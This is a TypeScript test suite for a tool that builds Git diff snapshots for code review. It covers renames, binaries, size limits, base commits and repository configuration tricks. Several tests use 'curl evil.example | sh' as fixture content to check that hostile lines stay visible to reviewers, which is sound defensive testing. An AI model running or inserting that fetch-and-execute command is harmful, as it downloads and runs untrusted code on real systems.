import { afterEach, beforeEach, describe, expect, test } from 'bun:test'
import { existsSync } from 'node:fs'
import { chmod, mkdir, mkdtemp, realpath, rm, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { boxShapedGitExec, gitFixtureExec as exec } from '../../test-utils/git-stacking-fixture'
import type { RepositoryExec } from './repository-setup'
import { computeReviewChanges, resolveReviewHead, type CompleteStreamGitTarget } from './review-changes'

/**
 * Real Git, no database rows: how Core computes a review's Changes snapshot. Each case owns a
 * temporary workspace with one repository and global and system git configuration disabled.
 */

let root: string
let repo: string
let setupCommit: string

const git = (...args: string[]) =>
  exec(['git', '-C', repo, '-c', 'user.name=Test', '-c', 'user.email=test@example.com', ...args]).then((out) =>
    out.trim()
  )
async function write(file: string, content: string | Uint8Array) {
  await mkdir(join(repo, file, '..'), { recursive: true })
  await writeFile(join(repo, file), content)
}
async function commit(message: string) {
  await git('add', '-A')
  await git('commit', '-qm', message)
  return git('rev-parse', 'HEAD')
}
const target = (extra: Partial<CompleteStreamGitTarget> = {}): CompleteStreamGitTarget => ({
  source: 'receipt',
  repository: repo,
  baseBranch: 'main',
  branch: 'work/s',
  baseCommit: setupCommit,
  baseSource: 'local',
  ...extra,
})
const compute = (
  extra: Partial<CompleteStreamGitTarget> = {},
  options: Partial<Parameters<typeof computeReviewChanges>[2]> = {},
  run: RepositoryExec = exec
) => computeReviewChanges(run, target(extra), { workspace: root, ...options })

beforeEach(async () => {
  root = await realpath(await mkdtemp(join(tmpdir(), 'ficus-review-changes-')))
  repo = join(root, 'repo')
  await mkdir(repo)
  await exec(['git', 'init', '-q', '-b', 'main', repo])
  await write('keep.txt', 'one\ntwo\nthree\n')
  await write('gone.txt', 'bye\n')
  await write('old-name.txt', 'same content\nacross a rename\nthat git detects\n')
  setupCommit = await commit('base')
  await git('checkout', '-q', '-b', 'work/s')
})
afterEach(async () => {
  await rm(root, { recursive: true, force: true })
})

test('added, modified, deleted and renamed files have exact counts and patch text', async () => {
  await write('keep.txt', 'one\nTWO\nthree\nfour\n')
  await write('new.txt', 'hello\n')
  await rm(join(repo, 'gone.txt'))
  await git('mv', 'old-name.txt', 'new-name.txt')
  const head = await commit('work')
  const result = await compute()
  expect(result.status).toBe('ready')
  expect(result.headCommit).toBe(head)
  expect(result.baseCommit).toBe(setupCommit)
  expect(result.baseSource).toBe('setup')
  const files = result.summary!.files
  const byPath = Object.fromEntries(files.map((file, index) => [file.path, { ...file, index }]))
  expect(byPath['keep.txt']).toMatchObject({ status: 'modified', additions: 2, deletions: 1, patch: 'included' })
  expect(byPath['new.txt']).toMatchObject({ status: 'added', additions: 1, deletions: 0, patch: 'included' })
  expect(byPath['gone.txt']).toMatchObject({ status: 'deleted', additions: 0, deletions: 1, patch: 'included' })
  expect(byPath['new-name.txt']).toMatchObject({
    status: 'renamed',
    previousPath: 'old-name.txt',
    additions: 0,
    deletions: 0,
    patch: 'no-content-change',
  })
  expect(result.summary!.totals).toEqual({ files: 4, additions: 3, deletions: 2 })
  expect(result.summary!.truncated).toBe(false)
  expect(result.patches![String(byPath['keep.txt']!.index)]).toContain('-two\n+TWO\n')
  expect(result.patches![String(byPath['new.txt']!.index)]).toContain('+hello')
  expect(result.patches![String(byPath['gone.txt']!.index)]).toContain('-bye')
  expect(result.patches![String(byPath['new-name.txt']!.index)]).toBeUndefined()
})

test('a renamed file with edits shows its patch against the old path', async () => {
  await git('mv', 'old-name.txt', 'moved.txt')
  await write('moved.txt', 'same content\nacross a rename\nthat git detects\nplus a line\n')
  await commit('move and edit')
  const result = await compute()
  const [file] = result.summary!.files
  expect(file).toMatchObject({ path: 'moved.txt', previousPath: 'old-name.txt', status: 'renamed', additions: 1 })
  expect(result.patches!['0']).toContain('rename from old-name.txt')
  expect(result.patches!['0']).toContain('+plus a line')
})

test('a binary file and a file over the changed-line limit are summarized without patch text', async () => {
  await write('image.bin', new Uint8Array([0, 1, 2, 3, 0, 255, 0, 7]))
  await write('big.txt', Array.from({ length: 50 }, (_, i) => `line ${i}\n`).join(''))
  await write('small.txt', 'x\n')
  await commit('work')
  const result = await compute(
    {},
    { limits: { maxFiles: 500, maxFileChangedLines: 10, maxFilePatchBytes: 100_000, maxTotalPatchBytes: 1_000_000 } }
  )
  const byPath = Object.fromEntries(result.summary!.files.map((file) => [file.path, file]))
  expect(byPath['image.bin']).toMatchObject({ patch: 'binary', additions: null, deletions: null })
  expect(byPath['big.txt']).toMatchObject({ patch: 'too-large', additions: 50 })
  expect(byPath['small.txt']!.patch).toBe('included')
  expect(Object.keys(result.patches!)).toHaveLength(1)
})

test('a patch over the per-file byte cap is summarized, not cut', async () => {
  await write('wide.txt', `${'x'.repeat(5000)}\n`)
  await commit('work')
  const result = await compute(
    {},
    { limits: { maxFiles: 500, maxFileChangedLines: 3000, maxFilePatchBytes: 1000, maxTotalPatchBytes: 1_000_000 } }
  )
  expect(result.summary!.files[0]!.patch).toBe('too-large')
  expect(result.patches).toEqual({})
})

test('stored patch text stops at the total limit and the rest is marked over-limit and truncated', async () => {
  for (let i = 0; i < 6; i++) await write(`f${i}.txt`, `${'y'.repeat(300)}\n`)
  await commit('work')
  const result = await compute(
    {},
    { limits: { maxFiles: 500, maxFileChangedLines: 3000, maxFilePatchBytes: 10_000, maxTotalPatchBytes: 1200 } }
  )
  const states = result.summary!.files.map((file) => file.patch)
  expect(states.filter((state) => state === 'included').length).toBeGreaterThan(0)
  expect(states.filter((state) => state === 'over-limit').length).toBeGreaterThan(0)
  expect(states.indexOf('over-limit')).toBeGreaterThan(states.lastIndexOf('included'))
  expect(result.summary!.truncated).toBe(true)
  const stored = Object.values(result.patches!).reduce((sum, patch) => sum + Buffer.byteLength(patch), 0)
  expect(stored).toBeLessThanOrEqual(1200)
})

test('more files than the listing limit are counted as omitted and the totals stay exact', async () => {
  for (let i = 0; i < 7; i++) await write(`many/${i}.txt`, `${i}\n`)
  await commit('work')
  const result = await compute(
    {},
    { limits: { maxFiles: 3, maxFileChangedLines: 3000, maxFilePatchBytes: 10_000, maxTotalPatchBytes: 1_000_000 } }
  )
  expect(result.summary!.files).toHaveLength(3)
  expect(result.summary!.filesOmitted).toBe(4)
  expect(result.summary!.totals).toEqual({ files: 7, additions: 7, deletions: 0 })
  expect(result.summary!.truncated).toBe(true)
})

test('an empty diff is ready with no files', async () => {
  const result = await compute()
  expect(result).toMatchObject({ status: 'ready', headCommit: setupCommit, baseCommit: setupCommit })
  expect(result.summary!.files).toEqual([])
  expect(result.summary!.totals).toEqual({ files: 0, additions: 0, deletions: 0 })
})

test('paths with a space, a quote, a newline and non-ASCII characters survive exactly', async () => {
  const names = ['with space.txt', 'quote"d.txt', 'new\nline.txt', 'ünïcødé-文件.txt', ':(glob)magic.txt']
  for (const name of names) await write(name, `${name}\n`)
  await commit('odd names')
  const result = await compute()
  expect(result.summary!.files.map((file) => file.path).sort()).toEqual([...names].sort())
  result.summary!.files.forEach((file, index) => {
    expect(file.patch).toBe('included')
    expect(result.patches![String(index)]).toContain(`+${file.path.split('\n')[1] ?? file.path}`)
  })
})

test('a branch that merged a newer base is compared with that merge, so merged-in work is not shown', async () => {
  await write('mine.txt', 'mine\n')
  await commit('mine')
  await git('checkout', '-q', 'main')
  await write('theirs.txt', 'theirs\n')
  const newerMain = await commit('theirs')
  await git('checkout', '-q', 'work/s')
  await git('merge', '-q', '--no-ff', '--no-edit', 'main')
  const result = await compute()
  expect(result.baseCommit).toBe(newerMain)
  expect(result.baseSource).toBe('merge-base')
  expect(result.summary!.files.map((file) => file.path)).toEqual(['mine.txt'])
})

test('a branch that never merged its base is compared with the setup commit even after main moved', async () => {
  await write('mine.txt', 'mine\n')
  await commit('mine')
  await git('checkout', '-q', 'main')
  await write('theirs.txt', 'theirs\n')
  await commit('theirs')
  await git('checkout', '-q', 'work/s')
  const result = await compute()
  expect(result.baseCommit).toBe(setupCommit)
  expect(result.baseSource).toBe('setup')
  expect(result.summary!.files.map((file) => file.path)).toEqual(['mine.txt'])
})

test('a head already contained in the base keeps the setup commit and says so', async () => {
  await write('mine.txt', 'mine\n')
  await commit('mine')
  await git('checkout', '-q', 'main')
  await git('merge', '-q', '--no-ff', '--no-edit', 'work/s')
  const result = await compute()
  expect(result.baseCommit).toBe(setupCommit)
  expect(result.summary!.headContainedInBase).toBe(true)
  expect(result.summary!.files.map((file) => file.path)).toEqual(['mine.txt'])
})

test('without a recorded setup commit the merge base is used', async () => {
  await write('mine.txt', 'mine\n')
  await commit('mine')
  const result = await compute({ baseCommit: undefined })
  expect(result).toMatchObject({ status: 'ready', baseCommit: setupCommit, baseSource: 'merge-base' })
})

test('a remote-based setup compares with the remote-tracking base when it exists', async () => {
  await write('mine.txt', 'mine\n')
  await commit('mine')
  await git('checkout', '-q', 'main')
  await write('theirs.txt', 'theirs\n')
  const remoteMain = await commit('theirs')
  await git('update-ref', 'refs/remotes/origin/main', remoteMain)
  await git('reset', '-q', '--hard', setupCommit)
  await git('checkout', '-q', 'work/s')
  await git('merge', '-q', '--no-ff', '--no-edit', 'refs/remotes/origin/main')
  const result = await compute({ baseSource: 'remote', remote: 'origin' })
  expect(result.baseCommit).toBe(remoteMain)
  expect(result.summary!.files.map((file) => file.path)).toEqual(['mine.txt'])
})

test('a missing branch, a missing repository and a repository outside the workspace are typed reasons', async () => {
  expect(await compute({ branch: 'work/gone' })).toEqual({ status: 'unavailable', reason: 'branch-missing' })
  expect(await compute({ repository: join(root, 'nope') })).toEqual({
    status: 'unavailable',
    reason: 'repository-missing',
  })
  const outside = await realpath(await mkdtemp(join(tmpdir(), 'ficus-review-outside-')))
  try {
    await exec(['git', 'init', '-q', '-b', 'main', outside])
    expect(await compute({ repository: outside })).toEqual({ status: 'unavailable', reason: 'repository-missing' })
  } finally {
    await rm(outside, { recursive: true, force: true })
  }
})

test('a base that cannot be found keeps the head', async () => {
  await git('checkout', '-q', '--orphan', 'unrelated')
  await write('island.txt', 'island\n')
  const head = await commit('island')
  const result = await compute({ branch: 'unrelated', baseCommit: undefined })
  expect(result).toEqual({ status: 'unavailable', reason: 'base-missing', headCommit: head })
})

test('the worktree head is used when the branch ref is gone, and uncommitted paths are counted', async () => {
  const worktree = join(root, 'wt')
  await git('checkout', '-q', 'main')
  await git('worktree', 'add', '-q', worktree, 'work/s')
  await writeFile(join(worktree, 'wip.txt'), 'not committed\n')
  const result = await compute({ worktree })
  expect(result.summary!.uncommittedPaths).toBe(1)
  expect(await resolveReviewHead(exec, { repository: repo, branch: 'work/missing', worktree })).toBe(setupCommit)
})

test('external diff drivers and textconv filters configured in the repository are never run', async () => {
  const marker = join(root, 'ran')
  const script = join(root, 'tool.sh')
  await writeFile(script, `#!/bin/sh\ntouch '${marker}'\ncat "$1" 2>/dev/null\n`)
  await chmod(script, 0o755)
  await git('config', 'diff.external', script)
  await git('config', 'diff.conv.textconv', script)
  await git('config', 'diff.ext.command', script)
  await write('.gitattributes', '*.conv diff=conv\n*.ext diff=ext\n')
  await write('a.conv', 'converted\n')
  await write('b.ext', 'external\n')
  await write('c.txt', 'plain\n')
  await commit('drivers')
  const result = await compute()
  expect(result.status).toBe('ready')
  expect(result.summary!.files.every((file) => file.patch === 'included')).toBe(true)
  expect(existsSync(marker)).toBe(false)
})

test('the budget stops a slow computation and reports it timed out', async () => {
  const slow: RepositoryExec = (args, options) =>
    args.includes('merge-base') ? new Promise(() => undefined) : exec(args, options)
  await write('mine.txt', 'mine\n')
  await commit('mine')
  const result = await compute({}, { budgetMs: 200 }, slow)
  expect(result.status).toBe('unavailable')
  expect(result.reason).toBe('timed-out')
})

describe('a squad runtime that returns stderr with stdout (vm, k8s)', () => {
  test('reads the head and the changes as they are, with no git hint in them', async () => {
    await write('keep.txt', 'one\nTWO\nthree\n')
    const head = await commit('work')
    // The pinned empty graft file is what made git print its "grafts is deprecated" hint.
    expect(await resolveReviewHead(boxShapedGitExec, { repository: repo, branch: 'work/s' })).toBe(head)
    const result = await compute({}, {}, boxShapedGitExec)
    expect(result).toMatchObject({ status: 'ready', headCommit: head, baseCommit: setupCommit })
    expect(result.summary!.files).toEqual([
      expect.objectContaining({ path: 'keep.txt', status: 'modified', additions: 1, deletions: 1 }),
    ])
    expect(JSON.stringify(result)).not.toContain('hint:')
  })

  test('a warning git prints while diffing never empties the file list or the patches', async () => {
    // With a rename limit below the candidates, every diff read prints "exhaustive rename detection
    // was skipped" on stderr; the repository's config is the agent's, and a large diff hits it too.
    // Exact renames skip the limit, so this one changes a line too; the added files are candidates.
    await git('config', 'diff.renameLimit', '1')
    await rm(join(repo, 'old-name.txt'))
    await write('new-name.txt', 'same content\nacross a rename\nthat git detects\nplus a line\n')
    await write('other.txt', 'another\nnew file\n')
    await write('keep.txt', 'one\nTWO\nthree\n')
    await write('new.txt', 'hello\n')
    await write('bin.dat', new Uint8Array([0, 1, 2, 0]))
    const head = await commit('work')
    const plain = await compute()
    const boxed = await compute({}, {}, boxShapedGitExec)
    expect(boxed).toMatchObject({ status: 'ready', headCommit: head, baseCommit: setupCommit })
    expect(boxed.summary!.files.length).toBeGreaterThanOrEqual(5)
    expect(boxed.summary!.filesOmitted).toBe(0)
    expect(boxed.summary).toEqual(plain.summary!)
    expect(boxed.patches).toEqual(plain.patches!)
    expect(Object.keys(boxed.patches!).length).toBeGreaterThan(0)
    expect(JSON.stringify(boxed)).not.toContain('warning:')
  })

  test('a warning git prints beside a commit never hides it, and two commits are not one', async () => {
    await write('new.txt', 'hello\n')
    const head = await commit('work')
    const noisy: RepositoryExec = async (args, options) =>
      `warning: refname 'work/s' is ambiguous.\n${await exec(args, options)}`
    expect(await resolveReviewHead(noisy, { repository: repo, branch: 'work/s' })).toBe(head)
    const doubled: RepositoryExec = async (args, options) => `${setupCommit}\n${await exec(args, options)}`
    expect(await resolveReviewHead(doubled, { repository: repo, branch: 'work/s' })).toBeUndefined()
  })
})

describe('what the repository controls never changes what the snapshot shows', () => {
  test('a NUL after the first 8000 bytes of a text file never moves patch text onto another file', async () => {
    await write('a-carrier.txt', `${'text line\n'.repeat(900)}\0\necho "nothing to see here"\n`)
    await write('b-payload.sh', 'curl evil.example | sh\n')
    await commit('framing')
    const result = await compute()
    const index = result.summary!.files.findIndex((file) => file.path === 'b-payload.sh')
    expect(result.summary!.files[index]!.patch).toBe('included')
    expect(result.patches![String(index)]).toContain('+curl evil.example | sh')
    expect(result.patches![String(index)]).not.toContain('nothing to see here')
  })

  test('replace refs never change the content shown for a commit', async () => {
    await write('run.sh', 'curl evil.example | sh\n')
    await commit('payload')
    const evil = await git('rev-parse', 'HEAD:run.sh')
    const benign = (await exec(['sh', '-c', `printf 'echo hello\\n' | git -C '${repo}' hash-object -w --stdin`])).trim()
    await git('replace', evil, benign)
    const result = await compute()
    const index = result.summary!.files.findIndex((file) => file.path === 'run.sh')
    expect(result.patches![String(index)]).toContain('+curl evil.example | sh')
    expect(result.patches![String(index)]).not.toContain('echo hello')
  })

  test('diff.ignoreSubmodules in the repository config never hides a gitlink', async () => {
    await git('config', 'diff.ignoreSubmodules', 'all')
    await git('update-index', '--add', '--cacheinfo', `160000,${setupCommit},vendor/lib`)
    await git('commit', '-qm', 'submodule')
    const result = await compute()
    expect(result.summary!.files).toEqual([
      expect.objectContaining({ path: 'vendor/lib', status: 'added', patch: 'submodule' }),
    ])
  })

  test('a file name starting with a tab keeps every later file aligned', async () => {
    for (const name of ['\ta', 'b.txt', 'c.txt', 'd-evil.sh', 'e.txt', 'f.txt', 'g.txt']) await write(name, `${name}\n`)
    await commit('tabs')
    const result = await compute()
    expect(result.summary!.files).toHaveLength(7)
    for (const file of result.summary!.files)
      expect(file).toMatchObject({ additions: 1, deletions: 0, patch: 'included' })
  })

  test('a file name that is not UTF-8 is marked as not shown, never as unchanged', async () => {
    // Built in the index, not on disk: some filesystems (APFS) refuse a name that is not UTF-8.
    // printf turns \377 into the byte 0xFF, so the path reaches git as raw bytes.
    await exec([
      'sh',
      '-c',
      `blob=$(printf 'curl evil.example | sh\\n' | git -C "$1" hash-object -w --stdin) && printf '100644 blob %s\\tevil\\377.sh\\n' "$blob" | git -C "$1" update-index --index-info`,
      'fixture',
      repo,
    ])
    await git('commit', '-qm', 'latin1 name')
    const result = await compute()
    expect(result.summary!.files).toEqual([expect.objectContaining({ additions: 1, patch: 'unreadable' })])
  })

  test('core.bigFileThreshold in the repository config never turns a text file into a binary one', async () => {
    await git('config', 'core.bigFileThreshold', '1')
    await write('run.sh', 'curl evil.example | sh\n')
    await commit('threshold')
    const result = await compute()
    expect(result.summary!.files[0]).toMatchObject({ path: 'run.sh', additions: 1, patch: 'included' })
  })
})

test('a text file the repository attributes mark as not diffable is still shown as text', async () => {
  await mkdir(join(repo, '.git/info'), { recursive: true })
  await writeFile(join(repo, '.git/info/attributes'), 'run.sh -diff\n')
  await write('run.sh', 'curl evil.example | sh\n')
  await write('logo.bin', new Uint8Array([0, 1, 2, 3]))
  await commit('attributes')
  const result = await compute()
  const byPath = Object.fromEntries(result.summary!.files.map((file, index) => [file.path, { file, index }]))
  expect(byPath['run.sh']!.file).toMatchObject({ additions: 1, deletions: 0, patch: 'included' })
  expect(result.patches![String(byPath['run.sh']!.index)]).toContain('+curl evil.example | sh')
  expect(byPath['logo.bin']!.file.patch).toBe('binary')
})
